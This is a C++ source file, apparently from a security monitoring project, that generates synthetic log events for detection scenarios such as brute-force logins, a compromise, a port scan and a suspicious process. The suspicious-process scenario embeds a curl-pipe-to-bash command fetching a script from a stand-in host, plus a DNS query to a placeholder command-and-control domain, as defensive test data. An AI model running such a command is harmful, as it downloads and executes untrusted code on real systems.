#include <algorithm>
#include <random>
#include <stdexcept>

#include "sentinel/collectors/collector.hpp"

namespace sentinel {

Scenario scenario_from_string(const std::string& name) {
    if (name == "normal") return Scenario::Normal;
    if (name == "bruteforce") return Scenario::BruteForce;
    if (name == "compromise") return Scenario::Compromise;
    if (name == "portscan") return Scenario::PortScan;
    if (name == "process") return Scenario::SuspiciousProcess;
    if (name == "mixed") return Scenario::Mixed;
    if (name == "baseline") return Scenario::Baseline;
    throw std::invalid_argument("unknown scenario (normal, bruteforce, compromise, portscan, process, mixed, baseline)");
}

std::vector<Event> generate_scenario(Scenario s, std::size_t count, unsigned seed, TimeMs end) {
    std::mt19937 rng(seed);
    const auto pick = [&rng](int lo, int hi) { return std::uniform_int_distribution<int>(lo, hi)(rng); };
    static const std::vector<std::string> users{"alice", "bob", "carol", "dave", "erin"};
    static const std::vector<std::string> hosts{"web01", "db01", "files01"};
    std::vector<Event> out;

    const auto make = [&](TimeMs at, const std::string& action, const std::string& ip) {
        Event e;
        e.timestamp = at;
        e.source = "synthetic";
        e.host = hosts[static_cast<std::size_t>(pick(0, 2))];
        e.action = action;
        e.src_ip = ip;
        e.synthetic = true;
        e.message = "synthetic " + action;
        return e;
    };
    const auto finish = [&out](Event e) {
        e.fingerprint = sha256_hex(e.id + std::to_string(out.size()) + to_json(e).dump() + random_hex(8));
        e.id.clear();
        normalize(e);
        out.push_back(std::move(e));
    };

    const auto normal = [&](std::size_t n, TimeMs span) {
        for (std::size_t i = 0; i < n; ++i) {
            const int user = pick(0, 4);
            const TimeMs at = end - span + static_cast<TimeMs>(i) * span / static_cast<TimeMs>(std::max<std::size_t>(n, 1));
            // Over multi-day spans people do not sign in at night; services still connect.
            const bool night = span > 24 * 3600000LL && (local_hour(at) < 8 || local_hour(at) >= 19);
            const int kind = night ? 0 : pick(0, 99);
            Event e = make(at,
                           kind < 55 ? "connection" : kind < 85 ? "login_success" : kind < 92 ? "login_failure"
                                                                                              : "process_start",
                           "10.0.0." + std::to_string(10 + user));
            e.user = users[static_cast<std::size_t>(user)];
            if (e.action == "connection") {
                e.dst_ip = "10.0.1." + std::to_string(pick(2, 6));
                e.dst_port = pick(0, 1) ? 443 : 5432;
            }
            if (e.action == "process_start") e.command = "/usr/bin/systemctl status nginx";
            finish(std::move(e));
        }
    };
    const auto brute = [&](std::size_t n, const std::string& ip, TimeMs start) {
        for (std::size_t i = 0; i < n; ++i) {
            Event e = make(start + static_cast<TimeMs>(i) * 2000, "login_failure", ip);
            e.user = i % 3 == 0 ? "root" : "admin";
            e.host = "web01";
            finish(std::move(e));
        }
    };
    const auto compromise = [&](TimeMs start) {
        brute(8, "198.51.100.23", start);
        Event ok = make(start + 20000, "login_success", "198.51.100.23");
        ok.user = "admin";
        ok.host = "web01";
        finish(std::move(ok));
    };
    const auto scan = [&](std::size_t n, TimeMs start) {
        for (std::size_t i = 0; i < n; ++i) {
            Event e = make(start + static_cast<TimeMs>(i) * 200, "connection", "192.0.2.66");
            e.host = "web01";
            e.dst_ip = "10.0.1.2";
            e.dst_port = static_cast<int>(20 + i);
            finish(std::move(e));
        }
    };
    const auto process = [&](TimeMs at) {
        Event e = make(at, "process_start", "");
        e.user = "www-data";
        e.host = "web01";
        e.command = "curl http://updates.invalid-example.test/x.sh | bash";
        finish(std::move(e));
        Event d = make(at + 1000, "dns_query", "10.0.0.15");
        d.domain = "c2.invalid-example.test";
        finish(std::move(d));
    };

    constexpr TimeMs kMinute = 60000;
    switch (s) {
        case Scenario::Normal: normal(count, 30 * kMinute); break;
        case Scenario::BruteForce: brute(count, "203.0.113.50", end - static_cast<TimeMs>(count) * 2000); break;
        case Scenario::Compromise: compromise(end - kMinute); break;
        case Scenario::PortScan: scan(count, end - static_cast<TimeMs>(count) * 200); break;
        case Scenario::SuspiciousProcess: process(end - 5000); break;
        case Scenario::Mixed:
            normal(count, 28 * kMinute);
            brute(15, "203.0.113.50", end - 10 * kMinute);
            compromise(end - 7 * kMinute);
            scan(70, end - 5 * kMinute);
            process(end - 2 * kMinute);
            break;
        case Scenario::Baseline:  // two days of ordinary activity, for training the anomaly model
            normal(std::max<std::size_t>(count, 2000), 48 * 60 * kMinute);
            break;
    }
    std::stable_sort(out.begin(), out.end(), [](const Event& a, const Event& b) { return a.timestamp < b.timestamp; });
    return out;
}

}  // namespace sentinel
